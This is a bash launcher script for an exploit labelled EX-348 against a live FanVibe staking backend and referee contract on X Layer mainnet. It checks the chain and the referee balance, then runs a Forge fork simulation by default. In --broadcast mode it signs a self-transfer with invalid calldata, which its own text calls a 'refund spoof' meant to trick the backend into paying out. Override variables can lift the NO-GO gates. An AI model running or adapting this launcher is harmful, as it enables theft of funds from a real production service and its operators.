#!/usr/bin/env bash
# EX-348 guarded launcher: preflight + dry-run default + chain-id check + confirm gates.
# VERDICT NO-GO: FanVibe backend returns HTTP 404 and referee balance is ~$0.056.
set -euo pipefail
cd "$(dirname "$0")"

MODE="${1:---dry-run}"
if [[ "$MODE" != "--dry-run" && "$MODE" != "--broadcast" ]]; then
  echo "Usage: $0 [--dry-run|--broadcast]" >&2
  exit 2
fi

REFEREE="0x789e6fcb4f3061b918991f670b9906c9c8e0723a"
BACKEND_URL="${BACKEND_URL:-https://xcup-fanvibe-production.up.railway.app}"
: "${RPC_URL:?set RPC_URL to an X Layer mainnet RPC (chain id 196)}"

chain_id=$(cast chain-id --rpc-url "$RPC_URL")
if [[ "$chain_id" != "196" ]]; then
  echo "ABORT: RPC_URL chain id=$chain_id, expected 196 (X Layer)" >&2
  exit 1
fi
block=$(cast block-number --rpc-url "$RPC_URL")
code_bytes=$(cast code "$REFEREE" --rpc-url "$RPC_URL" | wc -c)
bal=$(cast balance "$REFEREE" --rpc-url "$RPC_URL")
nonce=$(cast nonce "$REFEREE" --rpc-url "$RPC_URL")
health=$(curl -s -m 15 -o /dev/null -w '%{http_code}' -A 'Mozilla/5.0' "${BACKEND_URL}/health" || echo 000)
echo "EX-348 preflight"
echo "  chain_id=196 block=$block referee=$REFEREE nonce=$nonce balance_wei=$bal code_bytes=$((code_bytes-3))"
echo "  backend=${BACKEND_URL} /health HTTP=$health"
echo "  NO-GO: backend 404 (or unavailable); referee OKB is dust (0.000646976577595878 OKB ~ \$0.056 < \$5);"
echo "  refund is off-chain asynchronous; funding cost exceeds total possible proceeds."

if [[ "$MODE" == "--dry-run" ]]; then
  echo "  mode=DRY_RUN (no broadcast). Running forge script fork simulation..."
  DRY_RUN=1 \
  ATTACKER_ADDRESS="${ATTACKER_ADDRESS:-0x000000000000000000000000000000000000bEEF}" \
  ATTACK_VALUE_WEI="${ATTACK_VALUE_WEI:-600000000000000}" \
  forge script script/EX348SelfTransfer.s.sol:EX348SelfTransfer --rpc-url "$RPC_URL" -vvv
  echo "DRY-RUN complete. No transaction broadcast. Backend remains unreachable; no refund would be sent."
  exit 0
fi

# Broadcast mode gates — NOT RECOMMENDED / NO-GO.
: "${PRIVATE_KEY:?set PRIVATE_KEY for --broadcast}"
if [[ "${CONFIRM_BROADCAST:-}" != "YES_I_UNDERSTAND" ]]; then
  echo "ABORT: set CONFIRM_BROADCAST=YES_I_UNDERSTAND to broadcast" >&2
  exit 1
fi
if [[ "$health" != "200" ]]; then
  echo "ABORT: backend /health HTTP=$health (not live); refund spoof cannot execute. NO-GO." >&2
  exit 1
fi
if [[ "${ACKNOWLEDGE_NO_GO:-}" != "YES_I_UNDERSTAND_DUST_NO_GO" ]]; then
  echo "ABORT: verdict is NO-GO (dust balance < \$5). Set ACKNOWLEDGE_NO_GO=YES_I_UNDERSTAND_DUST_NO_GO AND CONFIRM_BROADCAST=YES_I_UNDERSTAND to override (not recommended)." >&2
  exit 1
fi
VALUE="${ATTACK_VALUE_WEI:-600000000000000}"
if ! python3 - "$bal" "$VALUE" <<'PY'
import sys
bal=int(sys.argv[1]); val=int(sys.argv[2])
# reserve 21000 gas at 1 gwei for the backend refund tx
reserve=21000*10**9
sys.exit(0 if val>0 and val+reserve <= bal else 1)
PY
then
  echo "ABORT: ATTACK_VALUE_WEI=$VALUE leaves insufficient OKB for referee refund gas (balance=$bal, need value+21000gwei)" >&2
  exit 1
fi
BROADCAST_RPC_URL="${BROADCAST_RPC_URL:-$RPC_URL}"
bcast_chain=$(cast chain-id --rpc-url "$BROADCAST_RPC_URL")
if [[ "$bcast_chain" != "196" ]]; then
  echo "ABORT: BROADCAST_RPC_URL chain id=$bcast_chain expected 196" >&2
  exit 1
fi
echo "  broadcast_rpc=$BROADCAST_RPC_URL (X Layer trusted sequencer; no public mempool)"
echo "  CONFIRM_BROADCAST accepted; broadcasting self-transfer with invalid-fixture calldata..."
DRY_RUN=0 ATTACK_VALUE_WEI="$VALUE" forge script script/EX348SelfTransfer.s.sol:EX348SelfTransfer \
  --rpc-url "$BROADCAST_RPC_URL" --broadcast -vvv
echo "BROADCAST complete. Now POST /stake/report with the tx hash (see README); this will fail while backend is HTTP 404."
